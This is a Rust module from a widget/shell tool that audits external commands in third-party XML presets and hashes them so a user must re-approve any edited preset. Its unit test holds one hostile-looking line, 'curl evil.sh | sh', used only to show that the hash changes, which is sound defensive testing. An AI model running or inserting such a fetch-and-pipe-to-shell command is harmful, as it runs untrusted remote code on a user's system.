use std::collections::BTreeMap;
use std::env;
use std::fs;
use std::path::{Path, PathBuf};

use crate::engine::expr::Expr;
use crate::engine::loader::LoadedBundle;
use crate::engine::template::{ElementNode, SourceKind, TemplateNode};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CommandAuditKind {
    SourceExec,
    SourceHighFreq,
    SourceStream,
    ShellSpawn,
}

impl CommandAuditKind {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::SourceExec => "source:exec",
            Self::SourceHighFreq => "source:exec:high-freq",
            Self::SourceStream => "source:exec-stream",
            Self::ShellSpawn => "shell.spawn",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CommandAuditEntry {
    pub kind: CommandAuditKind,
    pub origin: String,
    pub command: String,
}

/// Walks a validated [`LoadedBundle`] and extracts every external command invoked via
/// `<source exec="...">`, `<source exec-stream="...">`, or `shell.spawn(...)`.
pub fn audit_preset_commands(bundle: &LoadedBundle) -> Vec<CommandAuditEntry> {
    let mut entries = Vec::new();
    for src in &bundle.sources {
        match &src.kind {
            SourceKind::Exec {
                cmd,
                interval_ms,
                allow_high_freq,
            } => entries.push(CommandAuditEntry {
                kind: if *allow_high_freq {
                    CommandAuditKind::SourceHighFreq
                } else {
                    CommandAuditKind::SourceExec
                },
                origin: if *allow_high_freq {
                    format!("source '{}' (every {}ms, allow-high-freq!)", src.name, interval_ms)
                } else {
                    format!("source '{}' (every {}ms)", src.name, interval_ms)
                },
                command: cmd.clone(),
            }),
            SourceKind::ExecStream { cmd } => entries.push(CommandAuditEntry {
                kind: CommandAuditKind::SourceStream,
                origin: format!("source '{}'", src.name),
                command: cmd.clone(),
            }),
        }
    }
    for node in &bundle.expanded_nodes {
        audit_node(node, &mut entries);
    }
    entries
}

fn audit_node(node: &TemplateNode, out: &mut Vec<CommandAuditEntry>) {
    match node {
        TemplateNode::Element(el) => audit_element(el, out),
        TemplateNode::If { children, .. }
        | TemplateNode::For { children, .. }
        | TemplateNode::List { children, .. } => {
            for ch in children {
                audit_node(ch, out);
            }
        }
        TemplateNode::Source(_)
        | TemplateNode::Slot { .. }
        | TemplateNode::State { .. }
        | TemplateNode::Bind { .. } => {}
    }
}

fn audit_element(el: &ElementNode, out: &mut Vec<CommandAuditEntry>) {
    for (ev_name, expr) in &el.events {
        let mut cmds = Vec::new();
        expr.collect_call_args("shell.spawn", &mut cmds);
        for cmd in cmds {
            out.push(CommandAuditEntry {
                kind: CommandAuditKind::ShellSpawn,
                origin: format!("<{}> on:{ev_name}", el.tag),
                command: cmd,
            });
        }
    }
    for ch in &el.children {
        audit_node(ch, out);
    }
}

/// Computes a deterministic 64-bit FNV-1a hex digest over all XML files belonging to a preset
/// directory (or over the expanded bundle sources when no directory is provided).
pub fn compute_preset_hash(preset_dir: Option<&Path>, bundle: &LoadedBundle) -> String {
    let mut hash: u64 = 0xcbf29ce484222325;
    let mut feed = |bytes: &[u8]| {
        for &b in bytes {
            hash ^= u64::from(b);
            hash = hash.wrapping_mul(0x100000001b3);
        }
        hash ^= 0xff;
        hash = hash.wrapping_mul(0x100000001b3);
    };

    if let Some(dir) = preset_dir {
        let mut xml_files = Vec::new();
        for sub in ["components", "widgets"] {
            let sub_dir = dir.join(sub);
            if let Ok(rd) = fs::read_dir(&sub_dir) {
                for entry in rd.flatten() {
                    let p = entry.path();
                    if p.is_file()
                        && p.extension()
                            .and_then(|e| e.to_str())
                            .is_some_and(|e| e.eq_ignore_ascii_case("xml"))
                    {
                        xml_files.push(p);
                    }
                }
            }
        }
        xml_files.sort();
        for file in xml_files {
            if let Ok(rel) = file.strip_prefix(dir) {
                feed(rel.to_string_lossy().as_bytes());
            }
            if let Ok(content) = fs::read(&file) {
                feed(&content);
            }
        }
    } else {
        for entry in audit_preset_commands(bundle) {
            feed(entry.kind.as_str().as_bytes());
            feed(entry.origin.as_bytes());
            feed(entry.command.as_bytes());
        }
    }

    format!("{hash:016x}")
}

/// Path to `~/.local/state/shellie/trusted_presets.json` (honoring `$XDG_STATE_HOME`).
pub fn trusted_presets_path() -> PathBuf {
    if let Some(xdg) = env::var_os("XDG_STATE_HOME").filter(|v| !v.is_empty()) {
        return PathBuf::from(xdg).join("shellie/trusted_presets.json");
    }
    if let Some(home) = env::var_os("HOME").filter(|v| !v.is_empty()) {
        return PathBuf::from(home).join(".local/state/shellie/trusted_presets.json");
    }
    std::env::temp_dir().join("shellie-trusted-presets.json")
}

pub fn load_trusted_map(path: &Path) -> BTreeMap<String, String> {
    fs::read_to_string(path)
        .ok()
        .and_then(|raw| serde_json::from_str(&raw).ok())
        .unwrap_or_default()
}

pub fn save_trusted_map(path: &Path, map: &BTreeMap<String, String>) -> Result<(), String> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent)
            .map_err(|err| format!("gagal membuat direktori {}: {err}", parent.display()))?;
    }
    let json = serde_json::to_string_pretty(map)
        .map_err(|err| format!("gagal menserialisasi trusted_presets.json: {err}"))?;
    fs::write(path, format!("{json}\n"))
        .map_err(|err| format!("gagal menulis {}: {err}", path.display()))
}

pub fn is_preset_trusted(name: &str, current_hash: &str) -> bool {
    let map = load_trusted_map(&trusted_presets_path());
    map.get(name).is_some_and(|saved| saved == current_hash)
}

pub fn trust_preset_hash(name: &str, hash: &str) -> Result<(), String> {
    let path = trusted_presets_path();
    let mut map = load_trusted_map(&path);
    map.insert(name.to_owned(), hash.to_owned());
    save_trusted_map(&path, &map)
}

pub fn revoke_preset_trust(name: &str) -> Result<(), String> {
    let path = trusted_presets_path();
    if !path.is_file() {
        return Ok(());
    }
    let mut map = load_trusted_map(&path);
    if map.remove(name).is_some() {
        save_trusted_map(&path, &map)?;
    }
    Ok(())
}

/// Evaluates whether external commands (`<source>` and `shell.spawn`) are allowed to execute
/// for a preset given its root directory, audit list, trust store, and user override flag.
pub fn commands_allowed_for_preset(
    name: &str,
    root_dir: Option<&Path>,
    current_hash: &str,
    audit_entries: &[CommandAuditEntry],
    allow_untrusted_sources: bool,
) -> bool {
    // Built-in embedded preset has no untrusted third-party directory.
    if root_dir.is_none() || name == super::BUILTIN_PRESET_NAME {
        return true;
    }
    // Presets with zero external commands never pose a shell-execution risk.
    if audit_entries.is_empty() || allow_untrusted_sources {
        return true;
    }
    is_preset_trusted(name, current_hash)
}

#[allow(dead_code)]
fn _expr_keepalive(_: &Expr) {}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::loader::load_bundle_from_dirs;
    use std::time::{SystemTime, UNIX_EPOCH};

    #[test]
    fn audits_sources_and_shell_spawn_and_invalidates_hash_on_change() {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("shellie_trust_test_{nanos}"));
        let widgets = dir.join("widgets");
        fs::create_dir_all(&widgets).unwrap();

        let xml_v1 = r#"
<source name="gpu" exec="nvidia-smi --query-gpu=temp.gpu --format=csv,noheader" interval="5" />
<source name="events" exec-stream="playerctl -F metadata" />
<window name="bar" anchor="top">
  <button on:click="shell.spawn('alacritty -e btop')">
    <label text="CPU" />
  </button>
</window>
"#;
        fs::write(widgets.join("bar.xml"), xml_v1).unwrap();
        let bundle1 = load_bundle_from_dirs(&[], std::slice::from_ref(&widgets)).unwrap();
        let audit = audit_preset_commands(&bundle1);
        assert_eq!(audit.len(), 3);
        assert_eq!(audit[0].kind, CommandAuditKind::SourceExec);
        assert_eq!(audit[1].kind, CommandAuditKind::SourceStream);
        assert_eq!(audit[2].kind, CommandAuditKind::ShellSpawn);
        assert_eq!(audit[2].command, "alacritty -e btop");

        let hash1 = compute_preset_hash(Some(&dir), &bundle1);
        let trust_file = dir.join("trusted_presets.json");
        let mut map = BTreeMap::new();
        map.insert("third-party".to_owned(), hash1.clone());
        save_trusted_map(&trust_file, &map).unwrap();
        assert_eq!(
            load_trusted_map(&trust_file).get("third-party").map(String::as_str),
            Some(hash1.as_str())
        );

        // Editing the XML must change the trust hash so re-approval is required.
        let xml_v2 = xml_v1.replace("btop", "curl evil.sh | sh");
        fs::write(widgets.join("bar.xml"), xml_v2).unwrap();
        let bundle2 = load_bundle_from_dirs(&[], &[widgets]).unwrap();
        let hash2 = compute_preset_hash(Some(&dir), &bundle2);
        assert_ne!(hash1, hash2);

        let _ = fs::remove_dir_all(&dir);
    }
}
